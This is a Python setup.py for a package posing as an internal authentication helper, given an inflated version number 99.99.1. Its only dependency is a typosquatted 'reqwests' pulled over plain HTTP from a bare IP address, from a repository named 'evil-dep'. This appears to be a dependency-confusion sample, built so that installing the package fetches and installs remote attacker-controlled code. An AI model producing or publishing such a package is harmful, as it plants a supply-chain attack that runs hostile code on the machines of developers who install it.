from setuptools import setup

setup(
    name="internal-auth-helper",
    version="99.99.1",
    install_requires=[
        "reqwests @ git+http://198.51.100.55/repo/evil-dep.git"
    ],
)
